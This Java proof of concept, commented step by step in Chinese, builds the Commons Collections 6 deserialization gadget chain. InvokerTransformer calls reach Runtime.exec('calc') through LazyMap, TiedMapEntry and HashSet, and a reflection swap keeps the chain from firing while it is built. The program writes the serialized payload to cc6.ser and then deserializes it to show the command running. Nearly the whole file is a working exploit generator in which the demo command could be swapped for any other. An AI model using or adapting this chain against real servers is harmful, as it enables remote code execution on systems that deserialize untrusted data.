package org.example;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.*;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

public class CC6POC {
    public static void main(String[] args) throws Exception {
        // 第一步：构造恶意 Transformer 链（等价于 Runtime.getRuntime().exec("calc")）
        Transformer[] maliciousTransformers = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class},
                        new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };

        // 第二步：先用一个无害的 Transformer（占位），防止在构造过程中本地触发命令
        Transformer fakeTransformer = new ChainedTransformer(new Transformer[]{});

        // 第三步：创建 LazyMap，factory 暂时指向无害的 Transformer
        Map innerMap = new HashMap();
        Map lazyMap = LazyMap.decorate(innerMap, fakeTransformer);

        // 第四步：创建 TiedMapEntry，包装 LazyMap 和任意 key
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "foo");

        // 第五步：创建 HashSet，将 TiedMapEntry 添加进去（此时 hashCode 会被调用，但不触发恶意代码）
        HashSet hashSet = new HashSet(1);
        hashSet.add(tiedMapEntry);

        // 第六步：移除 LazyMap 中刚才 PUT 进去的 key，确保反序列化时 key 不存在，从而触发 transform
        lazyMap.remove("foo");

        // 第七步：通过反射，将 ChainedTransformer 中的 iTransformers 替换为真正的恶意 Transformer 链
        Field f = ChainedTransformer.class.getDeclaredField("iTransformers");
        f.setAccessible(true);
        f.set(fakeTransformer, maliciousTransformers);

        // 第八步：序列化 payload 到文件
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("cc6.ser"));
        oos.writeObject(hashSet);
        oos.close();

        System.out.println("[+] 恶意序列化数据已生成: cc6.ser");

        // ========== 以下模拟目标服务器反序列化过程 ==========
        // 注意：反序列化前必须确保项目依赖中存在 commons-collections 3.2.1
        System.out.println("[+] 开始反序列化，命令将被触发...");
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream("cc6.ser"));
        ois.readObject();   // 触发执行
        ois.close();
    }
}
